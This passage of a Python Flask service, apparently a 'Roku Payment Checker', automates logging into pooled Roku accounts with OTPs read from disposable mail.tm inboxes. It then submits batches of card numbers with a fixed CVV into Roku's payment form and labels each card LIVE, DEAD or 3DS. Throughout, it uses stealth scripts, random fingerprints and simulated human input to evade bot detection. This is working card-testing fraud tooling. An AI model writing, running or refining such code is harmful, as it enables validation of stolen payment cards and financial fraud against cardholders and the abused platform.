                    timeout=OTP_WAIT, ignore_ids=ignored_ids
                )
                if not otp:
                    logger.error("   ❌ OTP nuevo no llegó")
                    return False

                # Rellenar nuevo OTP
                if not self._fill_otp(page, otp):
                    logger.error("   ❌ No se pudo rellenar OTP nuevo")
                    return False

                otp_completed_at = time.time()
                otp_retry_count += 1
                logger.info(
                    f"   ⏳ OTP nuevo enviado (retry {otp_retry_count}). "
                    f"Esperando resultado..."
                )
                continue

            # --- Si pasó tiempo sin redirect tras OTP → abortar ---
            if otp_completed_at and (time.time() - otp_completed_at > POST_OTP_REDIRECT_WAIT):
                logger.error(
                    f"   ❌ Roku NO redirigió tras {POST_OTP_REDIRECT_WAIT}s. "
                    f"URL: {page.url}"
                )
                try:
                    page.screenshot(path='/tmp/login_timeout.png', full_page=True)
                    with open('/tmp/login_timeout.html', 'w', encoding='utf-8') as f:
                        f.write(page.content())
                    logger.info("   💾 Guardado /tmp/login_timeout.{png,html}")
                except Exception:
                    pass
                return False

            time.sleep(1)

        logger.error(f"   ❌ Timeout esperando login. URL: {page.url}")
        return False
    def _check_keep_logged_in(self, page):
        logger.info("🔒 Checkbox 'Mantener sesión iniciada'...")
        text_patterns = [
            r'mantener la sesi[oó]n iniciada',
            r'mantener sesi[oó]n iniciada',
            r'keep me signed in',
            r'keep me logged in',
            r'remember me',
            r'recordarme',
        ]
        for txt in text_patterns:
            try:
                label = page.get_by_text(re.compile(txt, re.IGNORECASE)).first
                if label.count() == 0 or not label.is_visible():
                    continue
                try:
                    inp = label.locator('xpath=ancestor-or-self::label').locator(
                        'input[type="checkbox"]'
                    ).first
                    if inp.count() > 0:
                        if inp.is_checked():
                            logger.info("   ✅ Ya estaba marcado")
                            return True
                        inp.check(force=True, timeout=3000)
                        logger.info("   ✅ Checkbox marcado")
                        self._human_delay(0.4, 0.7)
                        return True
                except Exception:
                    pass
                try:
                    box = label.bounding_box()
                    if box:
                        self._human_move_to(
                            page,
                            box['x'] + box['width'] / 2,
                            box['y'] + box['height'] / 2,
                        )
                        self._human_delay(0.2, 0.4)
                    label.click(timeout=3000)
                    logger.info("   ✅ Click en label")
                    self._human_delay(0.4, 0.7)
                    return True
                except Exception:
                    pass
            except Exception:
                continue

        for sel in [
            'input[type="checkbox"][id*="remember" i]',
            'input[type="checkbox"][name*="remember" i]',
            'input[type="checkbox"][id*="keep" i]',
            'input[type="checkbox"][name*="keep" i]',
        ]:
            try:
                loc = page.locator(sel).first
                if loc.count() == 0 or not loc.is_visible():
                    continue
                if loc.is_checked():
                    return True
                loc.check(force=True, timeout=3000)
                logger.info(f"   ✅ Checkbox marcado ({sel})")
                self._human_delay(0.4, 0.7)
                return True
            except Exception:
                continue

        logger.info("   ℹ️ No se encontró checkbox")
        return False

    def login_existing_account(self, page, email, password, email_id, mailtm_password=None):
        email_client = MailTMEmail(
            email_id=email_id,
            email_addr=email,
            password=mailtm_password,
        )

        logger.info(f"🔑 Login → {email}")
        try:
            page.goto(ROKU_PAYMENT_URL, wait_until='domcontentloaded', timeout=60000)
        except PlaywrightTimeout:
            pass
        self._human_delay(2, 4)
        self._warmup(page, seconds=4)

        if ('signin' not in page.url.lower() and 'login' not in page.url.lower()
                and 'my.roku.com' in page.url.lower()):
            logger.info(f"   ✅ Ya había sesión → {page.url}")
            return True

        if not self._try_fill(
            page,
            ['input[type="email"]', 'input#email', 'input[name="email"]', 'input[name="username"]'],
            email, "EMAIL",
        ):
            logger.error("   ❌ No se pudo rellenar email")
            return False
        self._human_delay(0.5, 1.2)

        password_visible = False
        for sel in ['input[type="password"]', 'input#password', 'input[name="password"]']:
            try:
                loc = page.locator(sel).first
                if loc.count() > 0 and loc.is_visible():
                    password_visible = True
                    break
            except Exception:
                pass

        if not password_visible:
            for txt in ['Next', 'Siguiente', 'Continue', 'Continuar']:
                try:
                    btn = page.get_by_role("button", name=re.compile(txt, re.IGNORECASE))
                    if btn.count() > 0 and btn.first.is_visible():
                        btn.first.click()
                        self._human_delay(1.5, 2.5)
                        break
                except Exception:
                    continue
            for sel in ['input[type="password"]', 'input#password']:
                try:
                    loc = page.locator(sel).first
                    if loc.count() > 0 and loc.is_visible():
                        password_visible = True
                        break
                except Exception:
                    pass

        if not password_visible:
            logger.error("   ❌ No apareció campo password")
            return False

        if not self._try_fill(
            page,
            ['input[type="password"]', 'input#password', 'input[name="password"]'],
            password, "PASSWORD",
        ):
            logger.error("   ❌ No se pudo rellenar password")
            return False
        self._human_delay(0.5, 1.2)

        self._check_keep_logged_in(page)

        # 🔥 SNAPSHOT: marcar todos los emails actuales como leídos
        #    antes de hacer login, para que wait_for_otp solo vea el NUEVO
        logger.info("📧 Marcando emails existentes como leídos (para ignorar OTPs viejos)...")
        try:
            initial_ignored = email_client.mark_all_seen()
        except Exception as e:
            logger.warning(f"⚠️ No se pudo hacer snapshot de emails: {e}")
            initial_ignored = set()

        submitted = False
        for txt in ['Sign In', 'Iniciar sesión', 'Iniciar Sesión', 'Log In', 'Login',
                    'Continuar', 'Submit']:
            try:
                btn = page.get_by_role("button", name=re.compile(txt, re.IGNORECASE))
                if btn.count() > 0 and btn.first.is_visible():
                    btn.first.click()
                    logger.info(f"   ✅ Clic '{txt}'")
                    submitted = True
                    break
            except Exception:
                continue

        if not submitted:
            try:
                page.keyboard.press("Enter")
                submitted = True
            except Exception:
                pass

        if not submitted:
            return False

        return self._wait_login_outcome(
            page, email_client,
            timeout=OTP_WAIT + 30,
            initial_ignore_ids=initial_ignored,
        )
    # ==================================================================
    # PAYMENT FLOW v6.1 — sin sleeps largos
    # ==================================================================
    def _process_payment(self, page, cards):
        PP = self.PAYMENT_PAUSE
        logger.info(f"💰 Iniciando flujo de pago ({len(cards)} tarjetas)...")
        logger.info(f"   📍 URL actual: {page.url}")

        # 🔥 NO settle largo. Directo al flujo humano.
        if not self._navigate_to_payment_page(page):
            logger.error("❌ No se pudo llegar a payment/account. Abortando.")
            return []

        # Settle corto solo para que pinte el DOM de payment
        self._human_delay(1.0, 2.0)

        if not self._open_card_panel_normal(page):
            logger.error("❌ No se pudo abrir panel de tarjeta")
            return []

        self._human_delay(PP, PP * 1.2)

        has_live = False
        last_exp = None
        results = []

        for idx, card_line in enumerate(cards):
            parts = card_line.split('|')
            if len(parts) < 4:
                continue
            card_number, exp_month, exp_year = parts[0], parts[1], parts[2]
            if len(exp_year) == 3:
                exp_year = "2030"
            exp_date = f"{exp_month}/{exp_year}"
            card_last4 = card_number[-4:]
            logger.info(f"   💳 Tarjeta {idx + 1}/{len(cards)}: ****{card_last4}")

            final_result = 'UNKNOWN'
            for attempt in range(1, MAX_RETRIES_PER_CARD + 1):
                try:
                    if attempt > 1 or idx > 0:
                        if self._modal_is_open(page):
                            pass
                        else:
                            if has_live:
                                self._click_replace_payment_method(page)
                            else:
                                self._open_card_panel_normal(page)
                            self._human_delay(PP, PP * 1.2)

                    if not self._fill_card_number_smart(page, card_number):
                        logger.warning("   ⚠️ No se pudo rellenar número")
                        continue

                    if idx == 0 or exp_date != last_exp:
                        if self._fill_mui_input(
                            page,
                            ['input#roku-pay-card-form-expiration'],
                            exp_date, "Fecha exp",
                        ):
                            last_exp = exp_date

                    self._fill_mui_input(
                        page,
                        ['input#roku-pay-card-form-cvv'],
                        FIXED_CVV, "CVV",
                    )

                    self._ensure_address_filled(page)

                    if not self._click_save_button(page):
                        logger.warning("   ⚠️ No se pudo clic en Guardar")
                        continue

                    result = self._detect_payment_result(
                        page, card_last4, timeout=20
                    )
                    logger.info(f"   📊 Resultado intento {attempt}: {result}")

                    if result == 'LIVE':
                        has_live = True
                        final_result = 'LIVE'
                        break
                    elif result == 'DEAD':
                        final_result = 'DEAD'
                        break
                    elif result == '3DS':
                        final_result = '3DS'
                        break
                    elif result == 'ERROR_TEMP':
                        logger.info(
                            f"   ↻ Reintentando ({attempt}/{MAX_RETRIES_PER_CARD})"
                        )
                        self._close_modal_x(page)
                        self._human_delay(2.0, 3.0)
                        continue
                    else:
                        logger.warning("   ⚠️ UNKNOWN → no reintentar")
                        final_result = 'UNKNOWN'
                        break

                except Exception as e:
                    logger.error(f"   ❌ Error intento {attempt}: {e}")
                    try:
                        self._close_modal_x(page)
                    except Exception:
                        pass
                    if attempt == MAX_RETRIES_PER_CARD:
                        final_result = 'UNKNOWN'
                    continue

            results.append({'card': f"****{card_last4}", 'status': final_result})
            logger.info(f"   📌 ****{card_last4} → {final_result}")
            self._human_delay(PP, PP * 1.2)

        logger.info("=" * 60)
        for r in results:
            logger.info(f"   {r['card']} → {r['status']}")
        logger.info("=" * 60)
        return results

    # ==================================================================
    # ENTRY POINT
    # ==================================================================
    def check_cards_with_stored(self, cards):
        tried_emails = []
        for attempt in range(1, MAX_ACCOUNT_RETRIES + 1):
            account = account_store.get_next_ready(exclude_emails=tried_emails)
            if not account:
                return {
                    'success': False,
                    'status': 'ERROR',
                    'message': 'No hay cuentas disponibles.',
                    'response': {},
                }

            email = account['email']
            email_id = account.get('email_id')
            mailtm_password = account.get('mailtm_password')
            tried_emails.append(email)
            logger.info(
                f"═══ [checker] Intento {attempt}/{MAX_ACCOUNT_RETRIES} cuenta={email} ═══"
            )

            playwright = browser = context = page = None
            try:
                playwright = sync_playwright().start()
                browser = self._launch_browser(playwright)
                context = browser.new_context(
                    user_agent=self._random_user_agent(),
                    viewport=self._random_viewport(),
                    locale='es-MX',
                    timezone_id='America/Mexico_City',
                    extra_http_headers={
                        'Accept-Language': 'es-MX,es;q=0.9,en-US;q=0.8,en;q=0.7',
                        'DNT': '1',
                    },
                )
                context.add_init_script(self._stealth_js())
                page = context.new_page()

                login_ok = self.login_existing_account(
                    page, email, account['password'], email_id, mailtm_password,
                )

                if not login_ok:
                    try:
                        content = page.content().lower()
                        dead_markers = [
                            'password is incorrect', 'contraseña incorrecta',
                            'invalid password', 'account not found', 'cuenta no encontrada',
                            'account is disabled', 'cuenta deshabilitada',
                        ]
                        is_really_dead = any(m in content for m in dead_markers)
                    except Exception:
                        is_really_dead = False

                    if is_really_dead:
                        logger.warning("   ❌ Cuenta inválida → expired")
                        account_store.mark_expired(email, "account_invalid_in_roku")
                    else:
                        logger.warning("   ⚠️ Login no completado → ready para reintento")
                        account_store.mark_ready(email, "login_retry_needed")

                    self._cleanup(page, context, browser, playwright)
                    continue

                # 🔥 SIN sleep post-login. Directo a payment.
                logger.info("⚡ Vamos directo a payment (Roku mata sesión en ~8s)")

                card_results = self._process_payment(page, cards)

                screenshot_b64 = None
                try:
                    ss = page.screenshot(full_page=True)
                    screenshot_b64 = base64.b64encode(ss).decode()
                except Exception:
                    pass

                self._cleanup(page, context, browser, playwright)

                any_determined = any(
                    r['status'] in ('LIVE', 'DEAD', '3DS') for r in card_results
                )
                if any_determined:
                    account_store.mark_used(
                        email, success=True, notes=f"cards={len(card_results)}"
                    )
                else:
                    account_store.mark_ready(email, notes="payment_all_unknown")

                return {
                    'success': any_determined,
                    'status': 'SUCCESS' if any_determined else 'ERROR',
                    'message': f'Cuenta {email} procesada ({len(card_results)} tarjetas)',
                    'email': email,
                    'card_results': card_results,
                    'response': {'screenshot': screenshot_b64},
                }

            except Exception as e:
                logger.error(f"❌ Excepción con {email}: {e}")
                account_store.mark_ready(email, f"exception: {str(e)[:80]}")
                try:
                    self._cleanup(page, context, browser, playwright)
                except Exception:
                    pass
                continue

        return {
            'success': False, 'status': 'ERROR',
            'message': f'Falló tras {MAX_ACCOUNT_RETRIES} cuentas',
            'response': {},
        }


# ================================================================
# ENDPOINTS
# ================================================================
@app.route('/')
def index():
    return jsonify({
        "status": "online",
        "service": "Roku Payment Checker (Mail.tm OTP)",
        "version": "6.1",
        "mode": "checker-only",
        "engine": "chromium",
        "provider": "mail.tm",
        "headless": HEADLESS,
        "account_stats": account_store.stats(),
        "endpoints": {
            "check_card": "POST /api/check-card",
            "accounts_list": "GET /api/accounts",
            "accounts_import": "POST /api/accounts/import",
            "accounts_export": "GET /api/accounts/export",
            "accounts_reset_in_use": "POST /api/accounts/reset-in-use",
            "accounts_reset_expired": "POST /api/accounts/reset-expired",
            "accounts_recover_stale": "POST /api/accounts/recover-stale {minutes}",
            "health": "GET /api/health",
        },
    })


@app.route('/api/health', methods=['GET'])
def health_check():
    return jsonify({
        'status': 'online',
        'version': '6.1',
        'mode': 'checker-only',
        'engine': 'chromium',
        'provider': 'mail.tm',
        'headless': HEADLESS,
        'account_stats': account_store.stats(),
        'timestamp': datetime.now().isoformat(),
    })


@app.route('/api/status', methods=['GET'])
def get_status():
    return jsonify({
        'active': checking_status['active'],
        'processed': checking_status['processed'],
        'success': checking_status['success'],
        'error': checking_status['error'],
        'current': checking_status['current'],
        'total': len(checking_status['results']),
    })


@app.route('/api/accounts', methods=['GET'])
def list_accounts_endpoint():
    status = request.args.get('status')
    accounts = account_store.list_accounts(status) if status else account_store.list_accounts()
    return jsonify({'stats': account_store.stats(), 'accounts': accounts})


@app.route('/api/accounts/import', methods=['POST'])
def import_accounts_endpoint():
    if not SYNC_TOKEN:
        return jsonify({'error': 'SYNC_TOKEN no configurado en el servidor'}), 500
    token = request.headers.get('X-Sync-Token', '')
    if token != SYNC_TOKEN:
        return jsonify({'error': 'Token inválido'}), 401

    data = request.json or {}
    accounts = data.get('accounts', [])
    if not isinstance(accounts, list):
        return jsonify({'error': 'accounts debe ser lista'}), 400
    result = account_store.import_accounts(accounts)
    logger.info(f"📥 Import: {result}")
    return jsonify({'success': True, **result})


@app.route('/api/accounts/export', methods=['GET'])
def export_accounts_endpoint():
    return jsonify(account_store.export_ready())


@app.route('/api/accounts/reset-in-use', methods=['POST'])
def reset_in_use_endpoint():
    n = account_store.reset_in_use()
    return jsonify({'success': True, 'reset': n})


@app.route('/api/accounts/reset-expired', methods=['POST'])
def reset_expired_endpoint():
    n = account_store.reset_expired()
    return jsonify({'success': True, 'reset': n})


@app.route('/api/accounts/recover-stale', methods=['POST'])
def recover_stale_endpoint():
    data = request.json or {}
    minutes = int(data.get('minutes', 5))
    n = account_store.recover_stale_in_use(minutes=minutes)
    logger.info(f"🔄 recover-stale({minutes}min) → {n} recuperadas")
    return jsonify({
        'success': True,
        'recovered': n,
        'stats': account_store.stats(),
    })


@app.route('/api/check-card', methods=['POST'])
def check_card():
    data = request.json or {}
    card = (data.get('card') or '').strip()
    cards_body = data.get('cards')
    amount = data.get('amount', '50')

    if isinstance(cards_body, list) and cards_body:
        cards_to_process = [str(c).strip() for c in cards_body if c]
    elif card and '|' in card:
        cards_to_process = [card]
    else:
        cards_to_process = list(CARD_INPUTS)

    if not cards_to_process:
        return jsonify({
            'success': False, 'status': 'ERROR',
            'message': 'Sin tarjetas a procesar', 'response': {},
        }), 400

    if not _check_lock.acquire(blocking=False):
        logger.warning("⏳ check-card rechazado: ya hay uno en progreso")
        return jsonify({
            'success': False,
            'status': 'BUSY',
            'message': 'Ya hay una verificación en progreso. Espera a que termine.',
            'response': {},
        }), 429

    try:
        account_store.recover_stale_in_use(minutes=10)
        ready_accounts = [
            a for a in account_store.list_accounts()
            if a.get('status') == 'ready'
        ]
        if not ready_accounts:
            logger.warning(
                f"❌ Sin cuentas ready. Stats: {account_store.stats()}"
            )
            return jsonify({
                'success': False,
                'status': 'NO_ACCOUNTS',
                'message': 'No hay cuentas ready. Importa o resetea cuentas primero.',
                'response': {},
            }), 409

        logger.info(
            f"🌐 [check-card] {len(cards_to_process)} tarjeta(s) | "
            f"stats={account_store.stats()}"
        )
        checker = RokuPaymentChecker(headless=HEADLESS)
        result = checker.check_cards_with_stored(cards_to_process)
        result['amount'] = amount
        return jsonify(result)

    except Exception as e:
        logger.error(f"❌ [check-card] Excepción: {e}")
        return jsonify({
            'success': False, 'status': 'ERROR',
            'message': f'Excepción: {str(e)[:200]}', 'response': {},
        }), 500

    finally:
        _check_lock.release()


# ================================================================
# BOOT con debug de Xvfb
# ================================================================
if __name__ == '__main__':
    port = int(os.environ.get('PORT', 8080))

    logger.info("=" * 70)
    logger.info("🔍 DIAGNÓSTICO DE ARRANQUE")
    logger.info(f"   HEADLESS env raw: '{os.environ.get('HEADLESS', '<NO DEFINIDO>')}'")
    logger.info(f"   DISPLAY env raw:  '{os.environ.get('DISPLAY', '<NO DEFINIDO>')}'")
    logger.info(f"   HEADLESS parsed:  {HEADLESS}")
    logger.info(f"   POST_OTP_REDIRECT_WAIT: {POST_OTP_REDIRECT_WAIT}s")

    # Verificar que Xvfb está corriendo si HEADLESS=false
    if not HEADLESS:
        try:
            ps = subprocess.run(
                ['ps', 'aux'], capture_output=True, text=True, timeout=5
            )
            if 'Xvfb' in ps.stdout:
                logger.info("   ✅ Xvfb detectado corriendo")
                # Extraer línea de Xvfb para ver el display
                for line in ps.stdout.splitlines():
                    if 'Xvfb' in line and 'grep' not in line:
                        logger.info(f"   📺 {line.strip()[:120]}")
                        break
            else:
                logger.error("   ❌ Xvfb NO está corriendo → headless=false fallará")
                logger.error("   ❌ Chromium se lanzará sin display")
        except Exception as e:
            logger.warning(f"   ⚠️ No se pudo verificar Xvfb: {e}")
    else:
        logger.warning("   ⚠️ HEADLESS=true → Xvfb es ignorado. Roku detectará bot.")
    logger.info("=" * 70)

    try:
        recovered = account_store.recover_stale_in_use(minutes=5)
        if recovered:
            logger.warning(f"🔄 Recuperadas {recovered} cuentas atascadas")
    except Exception as e:
        logger.warning(f"⚠️ No se pudo recuperar cuentas stale: {e}")

    logger.info(f"📦 Store: {os.path.abspath(account_store.STORE_FILE)}")
    logger.info(f"📊 Stats: {account_store.stats()}")
    logger.info(f"🔐 SYNC_TOKEN: {'✅ configurado' if SYNC_TOKEN else '⚠️ FALTA'}")
    logger.info(f"🚀 Producción v6.1 puerto {port} | Headless: {HEADLESS}")
    app.run(host='0.0.0.0', port=port)